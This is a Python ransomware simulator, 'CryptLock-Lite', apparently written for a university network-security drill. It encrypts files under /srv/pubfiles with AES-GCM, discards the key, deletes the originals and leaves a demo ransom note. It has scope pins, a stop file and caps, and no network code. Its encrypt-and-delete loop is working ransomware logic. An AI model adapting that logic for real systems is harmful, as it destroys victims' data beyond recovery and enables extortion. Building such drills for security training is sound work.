"""CryptLock-Lite — sanctioned decoy-only ransomware simulator (Act 1 / S1).

Deliberately absent: persistence, C2/network, lateral movement, anti-analysis.
Copy via scp for a drill and remove afterward; never install permanently.
"""
import argparse
import os
from pathlib import Path
import time

from cryptography.hazmat.primitives.ciphers.aead import AESGCM

ALLOWED_ROOT = Path("/srv/pubfiles")
MAX_RUNTIME_S = 30.0
MAX_FILES = 500
SUFFIX = ".cryptlock"
NOTE_NAME = "README_DEMO.txt"
BANNER = "SANCTIONED CLASS-PROJECT DEMO STRAIN (CryptLock-Lite, decoy-only)"
RANSOM_NOTE = (
    f"{BANNER}\n"
    "This directory was encrypted during an authorized Network Security (ET234302) drill.\n"
    "Scope is pinned to /srv/pubfiles. Restore from the immutable backup copy.\n"
)


def _within(path: Path, root: Path) -> bool:
    try:
        path.resolve().relative_to(root.resolve())
        return True
    except ValueError:
        return False


def _stop_triggered(stop_file: Path | None, target: Path) -> bool:
    if (target / "STOP").exists():
        return True
    return stop_file is not None and stop_file.exists()


def _iter_candidates(target: Path, root: Path):
    for dirpath, dirnames, filenames in os.walk(target, followlinks=False):
        current = Path(dirpath)
        # Prune symlinks and any directory that resolves outside allowed_root.
        dirnames[:] = sorted(
            d for d in dirnames
            if not (current / d).is_symlink() and _within(current / d, root)
        )
        for name in sorted(filenames):
            if name in {NOTE_NAME, "STOP"} or name.endswith(SUFFIX):
                continue
            candidate = current / name
            if candidate.is_symlink() or not candidate.is_file():
                continue
            if not _within(candidate, root):
                continue
            yield candidate


def run(
    target: Path = ALLOWED_ROOT,
    *,
    allowed_root: Path = ALLOWED_ROOT,
    stop_file: Path | None = None,
    max_runtime_s: float = MAX_RUNTIME_S,
    max_files: int = MAX_FILES,
    clock=time.monotonic,
) -> dict:
    """Encrypt regular files inside allowed_root using AES-256-GCM."""
    target_path = Path(target)
    root_path = Path(allowed_root)
    if not _within(target_path, root_path):
        raise ValueError(f"Refusing target outside ALLOWED_ROOT ({root_path}): {target_path}")
    if not target_path.is_dir():
        raise FileNotFoundError(f"Decoy directory does not exist: {target_path}")
    if _stop_triggered(stop_file, target_path):
        return {"encrypted": 0, "reason": "stop-file", "target": str(target_path)}

    print(f"[cryptlock_lite] {BANNER} target={target_path}", flush=True)
    cipher = AESGCM(AESGCM.generate_key(bit_length=256))
    start = clock()
    encrypted = 0
    reason = "completed"

    for path in _iter_candidates(target_path, root_path):
        if _stop_triggered(stop_file, target_path):
            reason = "stop-file"
            break
        if clock() - start >= max_runtime_s:
            reason = "runtime-cap"
            break
        if encrypted >= max_files:
            reason = "file-count-cap"
            break

        plaintext = path.read_bytes()
        nonce = os.urandom(12)
        ciphertext = cipher.encrypt(nonce, plaintext, None)
        out = path.with_name(path.name + SUFFIX)
        out.write_bytes(nonce + ciphertext)
        path.unlink()
        encrypted += 1

    if encrypted > 0:
        (target_path / NOTE_NAME).write_text(RANSOM_NOTE, encoding="utf-8")

    print(f"[cryptlock_lite] finished encrypted={encrypted} reason={reason}", flush=True)
    return {"encrypted": encrypted, "reason": reason, "target": str(target_path)}


def main():
    parser = argparse.ArgumentParser(description=BANNER)
    parser.add_argument("--target", type=Path, default=ALLOWED_ROOT)
    parser.add_argument("--stop-file", type=Path, default=ALLOWED_ROOT / "STOP")
    parser.add_argument("--max-runtime-s", type=float, default=MAX_RUNTIME_S)
    parser.add_argument("--max-files", type=int, default=MAX_FILES)
    args = parser.parse_args()
    # CLI never overrides ALLOWED_ROOT.
    run(
        target=args.target,
        allowed_root=ALLOWED_ROOT,
        stop_file=args.stop_file,
        max_runtime_s=min(args.max_runtime_s, MAX_RUNTIME_S),
        max_files=min(args.max_files, MAX_FILES),
    )


if __name__ == "__main__":
    main()
